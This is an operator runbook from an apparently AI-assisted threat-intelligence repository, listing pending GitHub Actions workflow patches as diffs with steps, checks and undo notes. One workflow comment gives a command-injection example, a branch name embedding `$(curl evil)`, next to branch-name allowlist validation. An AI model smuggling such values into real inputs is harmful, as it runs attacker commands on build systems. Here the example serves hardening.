# Waiting for the operator

What only you can do, where it is, and how to do it. This page is the one current list and stands alone. It replaces older lists in the reports under `docs/audits/`.

A Claude session does not change a file under `.github/workflows/`: a workflow runs with rights of its own, so a person applies the change. It waits here until you do. Whether GitHub would refuse a session that tried is [not verified](security.md#can-a-run-change-a-workflow).

## All open items

| # | What you get | Patch file | Changes | Depends on | Risk | Advice |
|---|---|---|---|---|---|---|
| 4 | [Reader key](#4-reader-key) | None, a setting of the routine | Nothing in the repository | Nothing | None. It costs money | When you want the last resort of the page reader back |
| 9 | [Time limits, and no token beside the site build](#9-time-limits-and-no-token-beside-the-site-build) | The diff in the section below | `auto-merge-claude.yml`, `compose-profile.yml`, `deploy-site.yml` | Nothing | Low. A job that runs longer than its limit is stopped | Take it |
| 10 | [No merge that drops one side](#10-no-merge-that-drops-one-side) | The diff in the section below | `auto-merge-claude.yml` | Nothing. It applies before or after item 9 | None known. The removed lines cannot run while `tools/merge_state.py` exists | Take it with item 9 |
| 11 | [The workflows call the pipeline commands](#11-the-workflows-call-the-pipeline-commands) | The diff in the section below | `auto-merge-claude.yml`, `cve-watch.yml`, `fire-watch.yml`, `deploy-site.yml` | `tools/ci.py` and `tools/gitconf.py` on `main` | Low for the deploy and the fire watch. Medium for the merge: every publication goes through it | Take it once `tools/test_ci.py` is green on `main`, and watch the first merge |
| 12 | [The profile check keeps the OpenCode copies](#12-the-profile-check-keeps-the-opencode-copies) | The diff in the section below | `compose-profile.yml` | `tools/harness_files.py` on `main` | Low. The job stages three more paths on an operator branch | Take it when you edit the profile or an agent definition on a branch of your own |

Items 9 to 12 are the workflow changes that wait. The steps on GitHub's settings that the security review proposes stand in [security.md](security.md#steps-for-the-operator). A number is not used again.

## Before every patch

**You need** a clone on your own computer and a GitHub account with write access. Not a Claude session. You go through a pull request. GitHub would let you push to `main` directly, but this repository does not do that, and the pull request gives you one place to read the change and to undo it.

**Do not apply a patch while an intel run or an audit is working.** You are clear when both hold:

1. <https://claude.ai/code/routines> shows no running session for this repository.
2. This prints nothing:

   ```bash
   git ls-remote --heads origin 'claude/*'
   ```

An intel run takes two hours as a rule and took five at most since November. An audit takes three to five.

**Three rules**

- The name of your branch must not begin with `claude/`. The merge workflow takes such branches and would merge yours before anybody read it.
- Commit with your own account. GitHub mails a failed scheduled run to the person who last changed its schedule.
- When `git apply --check` prints an error, stop. The workflow has changed since the patch was written. Ask a Claude session to write the patch again.

## 4. Reader key

The page reader has a last resort, a paid service (`jina`). Its keys have been out of credit since 2026-12-24. The fires work without it. A page that needs it is read another way or named as a gap.

1. Create a key at <https://jina.ai/api-dashboard/>.
2. Open the environment of the routine on claude.ai and put the key into the variable `JINA_API_KEYS`. Several keys are separated by commas. Never write a key into a file of this repository or into a chat.

**Check:** `python3 tools/fetch_source.py jina-usage` in a session with that environment prints the balance.

**Undo:** remove the variable.

Details: [operating.md](operating.md#4-set-up-the-routines), step 4.

## 9. Time limits, and no token beside the site build

**What it does.** The merge gets a limit of 20 minutes, the deploy 30 and the profile check 15. Without one a job that hangs runs for six hours, and the merge workflow holds up every later branch meanwhile. The deploy also takes its token off the disk before it builds the site. The step that publishes has its own.

**Why.** The build runs code that runs may change. It needs no token, so it should find none.

```diff
diff --git a/.github/workflows/auto-merge-claude.yml b/.github/workflows/auto-merge-claude.yml
index 346f9b9a8..4b5d63a6d 100644
--- a/.github/workflows/auto-merge-claude.yml
+++ b/.github/workflows/auto-merge-claude.yml
@@ -77,6 +77,7 @@ concurrency:
 jobs:
   merge:
     runs-on: ubuntu-latest
+    timeout-minutes: 20
     steps:
       - name: Clone repo (shell-only, no Actions)
         env:
diff --git a/.github/workflows/compose-profile.yml b/.github/workflows/compose-profile.yml
index 8b5a007d5..193717e3c 100644
--- a/.github/workflows/compose-profile.yml
+++ b/.github/workflows/compose-profile.yml
@@ -51,6 +51,7 @@ concurrency:
 jobs:
   compose:
     runs-on: ubuntu-latest
+    timeout-minutes: 15
     steps:
       - name: Clone repo (shell-only, no Actions)
         env:
diff --git a/.github/workflows/deploy-site.yml b/.github/workflows/deploy-site.yml
index 8e8ee1e7f..e3abfbeb6 100644
--- a/.github/workflows/deploy-site.yml
+++ b/.github/workflows/deploy-site.yml
@@ -51,6 +51,7 @@ permissions:
 jobs:
   build-and-deploy:
     runs-on: ubuntu-latest
+    timeout-minutes: 30
     # No `if:` on the auto-merge conclusion: the job always builds the current
     # `main`, so deploying after a failed merge is harmless. A skipped run
     # used to cancel the in-flight deploy and leave the site stale.
@@ -74,6 +75,10 @@ jobs:
           # so the build no longer depends on adding-commit dates.
           git fetch --no-tags origin main
           git checkout -B main origin/main
+          # The build needs no token, so none stays on disk while it runs. The
+          # publish step below brings its own.
+          git remote remove origin
+          rm -f .git/FETCH_HEAD
 
       - name: Build site bundle
         run: python3 site/build.py
```

**Steps:** copy the diff into a file outside the repository, run `git apply --check <file>` and `git apply <file>`, and bring the change to `main` through a pull request, as in [Before every patch](#before-every-patch).

**Check:** start **Deploy GitHub Pages site** by hand under **Actions**. It ends green and the site shows the newest run.

**Undo:** revert the pull request.

**When not:** when a deploy or a merge has taken longer than half of its limit. The durations stand under **Actions**. They were not available when the limits were chosen.

## 10. No merge that drops one side

**What it does.** When a branch and `main` changed the same state file, the merge workflow calls `tools/merge_state.py`, which keeps the work of both sides. The workflow still holds an older way for the case that this tool is missing: it takes the whole file of one side. The patch removes it. Should the tool ever be missing, the merge stops with an error.

**Why.** The older way throws away what the other side recorded, such as the CVE records of a run. The tool is on `main`, so these lines have no use.

```diff
diff --git a/.github/workflows/auto-merge-claude.yml b/.github/workflows/auto-merge-claude.yml
index 346f9b9a8..0fdf83c44 100644
--- a/.github/workflows/auto-merge-claude.yml
+++ b/.github/workflows/auto-merge-claude.yml
@@ -38,12 +38,9 @@ name: Auto-merge claude/* branches to main
 #         - entities/registry.yaml    block merge by entity key (both
 #                                     sides' new entities survive)
 #         - state/coverage_backlog.md row merge (struck on either side wins)
-#      The former whole-file `--ours` / `--theirs` fallback discarded the
-#      other side's work: a concurrent fire's CVE records, its registered
-#      entities (leaving its entries pointing at keys that no longer
-#      existed) and its source-recipe fixes. If merge_state.py is absent
-#      (a branch cut before it existed AND main without it) the legacy
-#      rules still apply. After resolution, complete the merge, push main,
+#      A whole side is never taken: that would discard a concurrent fire's
+#      CVE records, entities and source-recipe fixes. After resolution,
+#      complete the merge, push main,
 #      delete the branch. Any path merge_state.py cannot prove sound, and
 #      any conflict outside these paths, fails loud with an `::error::`
 #      annotation so the operator notices and resolves.
@@ -204,51 +201,14 @@ jobs:
           # Conflict — resolve the shared state files structurally (see the
           # header). merge_state.py exits 0 when every conflicted path is
           # resolved; otherwise it leaves the rest in the index and lists them.
-          if [ -f tools/merge_state.py ]; then
-            if python3 tools/merge_state.py resolve; then
-              git commit -m "Auto-merge $BRANCH into main (state files merged structurally by tools/merge_state.py)"
-              git push origin main
-              delete_branch
-              echo "Merged $BRANCH into main (merge commit + structural state merge); deleted feature branch."
-              exit 0
-            fi
-            echo "::error::Merge conflict that tools/merge_state.py could not resolve; resolve manually."
-            git diff --name-only --diff-filter=U
-            git merge --abort || true
-            exit 1
-          fi
-
-          # Legacy fallback (merge_state.py not present on either side).
-          UNRESOLVED=""
-          while IFS= read -r conflict_path; do
-            [ -z "$conflict_path" ] && continue
-            case "$conflict_path" in
-              state/cves_seen.json|state/source_health.json|entities/registry.yaml)
-                echo "::notice::auto-resolving $conflict_path with --ours (routine's fresh state)"
-                git checkout --ours -- "$conflict_path"
-                git add -- "$conflict_path"
-                ;;
-              sources/sources.json)
-                echo "::notice::auto-resolving $conflict_path with --theirs (main's curated sources)"
-                git checkout --theirs -- "$conflict_path"
-                git add -- "$conflict_path"
-                ;;
-              *)
-                UNRESOLVED="${UNRESOLVED}${conflict_path}"$'\n'
-                ;;
-            esac
-          done < <(git diff --name-only --diff-filter=U)
-
-          if [ -n "$UNRESOLVED" ]; then
-            echo "::error::Merge conflict in paths outside the auto-resolution rules; resolve manually."
-            printf '%s' "$UNRESOLVED"
-            git merge --abort || true
-            exit 1
+          if python3 tools/merge_state.py resolve; then
+            git commit -m "Auto-merge $BRANCH into main (state files merged structurally by tools/merge_state.py)"
+            git push origin main
+            delete_branch
+            echo "Merged $BRANCH into main (merge commit + structural state merge); deleted feature branch."
+            exit 0
           fi
-
-          # All conflicts auto-resolved — complete the merge.
-          git commit -m "Auto-merge $BRANCH into main (auto-resolved: state/* → ours, sources/sources.json → theirs)"
-          git push origin main
-          delete_branch
-          echo "Merged $BRANCH into main (merge commit + auto-resolution); deleted feature branch."
-          exit 0
+          echo "::error::Merge conflict that tools/merge_state.py could not resolve; resolve manually."
+          git diff --name-only --diff-filter=U
+          git merge --abort || true
+          exit 1
```

**Steps:** copy the diff into a file outside the repository, run `git apply --check <file>` and `git apply <file>`, and bring the change to `main` through a pull request, as in [Before every patch](#before-every-patch).

**Check:** the next run's branch merges, and **Actions** shows a green **Auto-merge**.

**Undo:** revert the pull request.

**When not:** when `tools/merge_state.py` is not on your `main`.

## 11. The workflows call the pipeline commands

**What it does.** Each of the four workflows keeps its triggers, its permissions, its concurrency group, its time limit and its shell-only clone. The bash that did the work is replaced by one call of `tools/ci.py`: the step `merge <branch>`, `cve-watch`, `fire-watch` or `site`. The step only hands the command GitHub's values (the branch, the commit of the push, the output file, the threshold). The CVE watch starts the deploy when the command says `main_changed=true`, where it read `pushed` before. The fire watch checks out two folders (`tools`, `config`), because its check is now a command of the repository.

**Why.** The same commands run on another host (a GitLab job, a cron line, the launcher), so the merge rules exist once and are tested once. `tools/test_ci.py` runs the bash this patch removes beside the command, on the same repositories, and compares the result for every case.

**What changes for you.** A merge that loses a race against another push to `main` now merges again on the new `main` (three attempts) where it failed before. The messages of a run are plain lines without `::error::` marks, so a failed run shows red without an annotation. Two names that only failed at the fetch before (`claude/` alone, a name with `..`) are refused at once.

```diff
diff --git a/.github/workflows/auto-merge-claude.yml b/.github/workflows/auto-merge-claude.yml
--- a/.github/workflows/auto-merge-claude.yml
+++ b/.github/workflows/auto-merge-claude.yml
@@ -42,9 +42,14 @@
 #      CVE records, entities and source-recipe fixes. After resolution,
 #      complete the merge, push main,
 #      delete the branch. Any path merge_state.py cannot prove sound, and
-#      any conflict outside these paths, fails loud with an `::error::`
-#      annotation so the operator notices and resolves.
+#      any conflict outside these paths, fails the run so the operator
+#      notices and resolves.
 #
+# The three cases, the allowlist of branch names and the delete are the
+# command `python3 tools/ci.py merge <branch>`, the same on every host. This file only
+# clones and hands it GitHub's values. tools/test_ci.py holds the bash this
+# file carried until then and proves that the command gives the same result.
+#
 # This workflow is shell-only — no third-party Actions — because the
 # org's policy restricts Actions to the OwlsNightCatch org. The work
 # `actions/checkout` would do is replaced with a manual `git init` +
@@ -91,125 +96,26 @@
           git config user.name  "Claude Code"
           git config user.email "noreply@anthropic.com"
 
-      - name: Determine source branch
-        id: branch
-        # Untrusted inputs (`github.event.inputs.branch`, `github.ref_name`)
-        # are read via env vars, NOT interpolated directly into the shell
-        # body. A branch named e.g. `claude/foo$(curl evil)` would otherwise
-        # let a workflow_dispatch caller — or a push of a pathological branch
-        # name — execute arbitrary shell here.
+      - name: Merge the branch into main
+        # The four cases, the allowlist of branch names and the delete with a
+        # lease are `python3 tools/ci.py merge <branch>` (its --help says each of them).
+        # This step only hands it GitHub's values. Untrusted inputs
+        # (`github.event.inputs.branch`, `github.ref_name`) are read via env
+        # vars, NOT interpolated into the shell body, and `--` keeps a name
+        # that begins with a dash from being read as an option.
         env:
           INPUT_BRANCH: ${{ github.event.inputs.branch }}
           REF_BRANCH: ${{ github.ref_name }}
-        run: |
-          set -euo pipefail
-          if [ -n "${INPUT_BRANCH:-}" ]; then
-            BRANCH="$INPUT_BRANCH"
-          else
-            BRANCH="$REF_BRANCH"
-          fi
-          # Strict allowlist for the branch name — must be `claude/<token>`
-          # where token is alphanumeric + `-` `_` `.` `/`. Anything else
-          # is rejected loudly. This is defence-in-depth: branch names with
-          # shell metacharacters cannot have come from the routine, but a
-          # workflow_dispatch caller could attempt one.
-          case "$BRANCH" in
-            claude/*) ;;
-            *)
-              echo "refused: branch '$BRANCH' is not under claude/" >&2
-              exit 1
-              ;;
-          esac
-          if printf '%s' "$BRANCH" | grep -qE '[^A-Za-z0-9._/-]'; then
-            echo "refused: branch '$BRANCH' contains disallowed characters" >&2
-            exit 1
-          fi
-          echo "name=$BRANCH" >> "$GITHUB_OUTPUT"
-
-      - name: Merge feature branch into main
-        env:
-          BRANCH: ${{ steps.branch.outputs.name }}
           EVENT: ${{ github.event_name }}
           PUSHED_SHA: ${{ github.sha }}
         run: |
           set -euo pipefail
-
-          # Pull the feature branch into local refs. The strict allowlist
-          # in the previous step guarantees `$BRANCH` cannot start with `-`.
-          if ! git fetch origin "$BRANCH"; then
-            # An earlier run that fetched a newer tip has already merged and
-            # deleted the branch: fine if this run's commit is in main.
-            # `ls-remote --exit-code` returns 2 only when the ref is absent,
-            # so a transport error still fails the run.
-            ls_rc=0
-            git ls-remote --exit-code --heads origin "refs/heads/$BRANCH" >/dev/null || ls_rc=$?
-            if [ "$EVENT" = "push" ] && [ "$ls_rc" -eq 2 ]; then
-              git fetch --no-tags origin main
-              if git merge-base --is-ancestor "$PUSHED_SHA" origin/main; then
-                echo "::notice::$BRANCH is gone and $PUSHED_SHA is already in main; nothing to do."
-                exit 0
-              fi
-            fi
-            echo "::error::could not fetch $BRANCH and its commit is not known to be in main."
-            exit 1
+          export CTIPILOT_OUTPUT="$GITHUB_OUTPUT"
+          BRANCH="${INPUT_BRANCH:-$REF_BRANCH}"
+          # Only a push names the commit that started this run. With it, a
+          # branch that an earlier run already merged and deleted is no error.
+          if [ "$EVENT" = "push" ]; then
+            python3 tools/ci.py merge --sha "$PUSHED_SHA" -- "$BRANCH"
+          else
+            python3 tools/ci.py merge -- "$BRANCH"
           fi
-
-          # Delete the branch only if it still points at the commit merged
-          # here. A push that lands in between keeps the branch, and its own
-          # run merges it (a plain delete would drop that commit).
-          TIP="$(git rev-parse "origin/$BRANCH")"
-          delete_branch() {
-            git push --force-with-lease="refs/heads/$BRANCH:$TIP" origin ":refs/heads/$BRANCH" || true
-          }
-
-          # Case 1 — fast-forward. Feature branch is a strict descendant
-          # of main. This is the common path when no other work landed
-          # on main during the routine's run.
-          if git merge-base --is-ancestor main "origin/$BRANCH"; then
-            echo "::notice::origin/$BRANCH fast-forwards from main; FF merge."
-            git merge --ff-only "origin/$BRANCH"
-            git push origin main
-            delete_branch
-            echo "Merged $BRANCH into main (fast-forward); deleted feature branch."
-            exit 0
-          fi
-
-          # Case 2 — already merged. Feature branch tip is an ancestor
-          # of main (e.g. PR-merged via the GitHub UI without deleting
-          # the branch, or a re-push of already-landed work). Just
-          # delete the feature branch.
-          if git merge-base --is-ancestor "origin/$BRANCH" main; then
-            echo "::notice::origin/$BRANCH is already in main; deleting feature branch."
-            delete_branch
-            echo "Deleted feature branch $BRANCH (already merged)."
-            exit 0
-          fi
-
-          # Case 3 — main advanced. Both branches have unique commits.
-          # Try a regular merge (creates a merge commit). Most routine
-          # runs touch disjoint paths (entries/<date>/<slug>.md and
-          # runs/<date>/<run-id>.md are unique per run; state JSON and
-          # registry appends are usually at non-overlapping positions),
-          # so git's auto-merge resolves cleanly.
-          echo "::warning::main advanced since $BRANCH was created; attempting merge commit."
-          if git merge --no-edit -m "Auto-merge $BRANCH into main" "origin/$BRANCH"; then
-            git push origin main
-            delete_branch
-            echo "Merged $BRANCH into main (merge commit); deleted feature branch."
-            exit 0
-          fi
-
-          # Conflict — resolve the shared state files structurally (see the
-          # header). merge_state.py exits 0 when every conflicted path is
-          # resolved; otherwise it leaves the rest in the index and lists them.
-          if python3 tools/merge_state.py resolve; then
-            git commit -m "Auto-merge $BRANCH into main (state files merged structurally by tools/merge_state.py)"
-            git push origin main
-            delete_branch
-            echo "Merged $BRANCH into main (merge commit + structural state merge); deleted feature branch."
-            exit 0
-          fi
-          echo "::error::Merge conflict that tools/merge_state.py could not resolve; resolve manually."
-          git diff --name-only --diff-filter=U
-          git merge --abort || true
-          exit 1
diff --git a/.github/workflows/cve-watch.yml b/.github/workflows/cve-watch.yml
--- a/.github/workflows/cve-watch.yml
+++ b/.github/workflows/cve-watch.yml
@@ -52,31 +52,11 @@
           GITHUB_TOKEN: ${{ github.token }}
         run: |
           set -euo pipefail
-          for attempt in 1 2 3; do
-            python3 tools/vuln.py watch
-            git add -- $(python3 tools/vuln.py watch --paths)
-            if git diff --cached --quiet; then
-              echo "Nothing new, nothing to commit."
-              exit 0
-            fi
-            git commit -q -m "cve-watch: $(date -u +%FT%H:%MZ)"
-            if git push -q origin main; then
-              echo "pushed=true" >> "$GITHUB_OUTPUT"
-              exit 0
-            fi
-            # A fire or another job was faster. Read again on its state: the
-            # command starts where that state stopped, so nothing is lost and
-            # no file has to be merged here.
-            echo "push attempt ${attempt} failed, reading again on the new main"
-            sleep $((attempt * 5))
-            git fetch -q --no-tags --depth=1 origin main
-            git reset -q --hard origin/main
-          done
-          echo "::error::push failed after 3 attempts"
-          exit 1
+          export CTIPILOT_OUTPUT="$GITHUB_OUTPUT"
+          python3 tools/ci.py cve-watch
 
       - name: Start the site deploy
-        if: ${{ steps.watch.outputs.pushed == 'true' }}
+        if: ${{ steps.watch.outputs.main_changed == 'true' }}
         env:
           GH_TOKEN: ${{ github.token }}
           REPO: ${{ github.repository }}
diff --git a/.github/workflows/deploy-site.yml b/.github/workflows/deploy-site.yml
--- a/.github/workflows/deploy-site.yml
+++ b/.github/workflows/deploy-site.yml
@@ -81,7 +81,7 @@
           rm -f .git/FETCH_HEAD
 
       - name: Build site bundle
-        run: python3 site/build.py
+        run: python3 tools/ci.py site
 
       - name: Publish to gh-pages branch
         env:
diff --git a/.github/workflows/fire-watch.yml b/.github/workflows/fire-watch.yml
--- a/.github/workflows/fire-watch.yml
+++ b/.github/workflows/fire-watch.yml
@@ -46,26 +46,11 @@
           git init -q .
           git remote add origin "https://x-access-token:${GH_TOKEN}@github.com/${REPO}.git"
           git fetch -q --no-tags --depth=1 --filter=blob:none origin main
+          # The check is a command of the repository, so two folders of it are checked out.
+          git sparse-checkout set tools config
+          git checkout -q -B main origin/main
 
       - name: Check the age of the newest intel fire
         env:
-          MAX_AGE_HOURS: ${{ inputs.max_age_hours || vars.FIRE_MAX_AGE_HOURS || '36' }}
-        run: |
-          set -euo pipefail
-          if ! [[ "$MAX_AGE_HOURS" =~ ^[1-9][0-9]{0,3}$ ]]; then
-            echo "::error::the threshold must be a whole number of hours from 1 to 9999."
-            exit 1
-          fi
-          files="$(git ls-tree -r --name-only origin/main -- runs/)"
-          last="$(grep -oE '[0-9]{4}-[0-9]{2}-[0-9]{2}T[0-9]{4}Z-intel\.md$' <<<"$files" | sort | tail -n 1 || true)"
-          if [ -z "$last" ]; then
-            echo "::error::no intel run record under runs/ on main."
-            exit 1
-          fi
-          started="$(date -u -d "${last:0:10} ${last:11:2}:${last:13:2}" +%s)"
-          age=$(( $(date +%s) - started ))
-          echo "Newest intel fire: ${last%.md}, $(( age / 3600 )) h ago (threshold ${MAX_AGE_HOURS} h)."
-          if [ "$age" -gt $(( MAX_AGE_HOURS * 3600 )) ]; then
-            echo "::error::no intel fire for $(( age / 3600 )) h (threshold ${MAX_AGE_HOURS} h). Newest: ${last%.md}. Check the routine and its last session."
-            exit 1
-          fi
+          CTIPILOT_FIRE_MAX_AGE_HOURS: ${{ inputs.max_age_hours || vars.FIRE_MAX_AGE_HOURS || '36' }}
+        run: python3 tools/ci.py fire-watch --no-fetch
```

**Steps:** copy the diff into a file outside the repository, run `git apply --check <file>` and `git apply <file>`, and bring the change to `main` through a pull request, as in [Before every patch](#before-every-patch).

**Check:** `python3 tools/test_ci.py` prints `19/19 passed` and the line "the workflow calls tools/ci.py merge". The next run's branch merges, and **Actions** shows a green **Auto-merge** whose log ends with `main_changed=true`. Start **Fire watch** by hand once: it prints the newest intel fire and its age.

**Undo:** revert the pull request. The commands stay in `tools/` and harm nothing.

**When not:** when `tools/ci.py` is not on your `main`, or while an intel run or an audit is working.

## 12. The profile check keeps the OpenCode copies

**What it does.** `python3 tools/compose_prompts.py --write` now also writes the OpenCode copies of the two agent definitions (`.opencode/agents/`), one line of `.opencode/plugins/ctipilot.ts` and `opencode.jsonc`. The workflow starts on a change to these files too, and on an operator branch it commits them with the composed prompts.

**Why.** Without the patch the check still fails loudly when a copy differs from its source. It only cannot repair an operator branch by itself: its commit leaves the regenerated copies out, and the branch stays in drift.

```diff
diff --git a/.github/workflows/compose-profile.yml b/.github/workflows/compose-profile.yml
--- a/.github/workflows/compose-profile.yml
+++ b/.github/workflows/compose-profile.yml
@@ -39,6 +39,9 @@
       - "prompts/verification.md"
       - ".claude/agents/cti-research.md"
       - ".claude/agents/cti-verification.md"
+      - "tools/harness_files.py"
+      - ".opencode/**"
+      - "opencode.jsonc"
   workflow_dispatch: {}
 
 permissions:
@@ -113,7 +116,7 @@
               exit 0
               ;;
             2)
-              echo "::error::config/org-profile.yaml is invalid — see the compose_prompts output above."
+              echo "::error::config/org-profile.yaml or an agent definition is invalid — see the compose_prompts output above."
               exit 1
               ;;
             3)
@@ -141,7 +144,10 @@
           git add prompts/cti-run.md \
                   prompts/verification.md \
                   .claude/agents/cti-research.md \
-                  .claude/agents/cti-verification.md
+                  .claude/agents/cti-verification.md \
+                  .opencode/agents \
+                  .opencode/plugins/ctipilot.ts \
+                  opencode.jsonc
           if git diff --cached --quiet; then
             echo "::notice::--write produced no staged changes (drift resolved elsewhere)."
             exit 0
```

**Steps:** copy the diff into a file outside the repository, run `git apply --check <file>` and `git apply <file>`, and bring the change to `main` through a pull request, as in [Before every patch](#before-every-patch).

**Check:** change a value of `config/org-profile.yaml` on a branch that does not start with `claude/` and push it. The run of **Compose org profile into prompts** commits the composed files, and `python3 tools/compose_prompts.py --check` on that branch exits 0.

**Undo:** revert the pull request.

**When not:** when `tools/harness_files.py` is not on your `main`.

## For the session that adds or closes an item

Write a workflow change as a file `operator-<name>.patch.md` with one ` ```diff ` block. Test that it applies to the workflow files of `main`. Add a row to the table and a section with the same parts: what it does, why, steps, check, undo, when not. When the change is on `main`, remove the row and the section and correct what describes the old state: [operating.md](operating.md), [architecture.md](architecture.md#workflows), `site/README.md` and the notes in `.claude/memory/`.
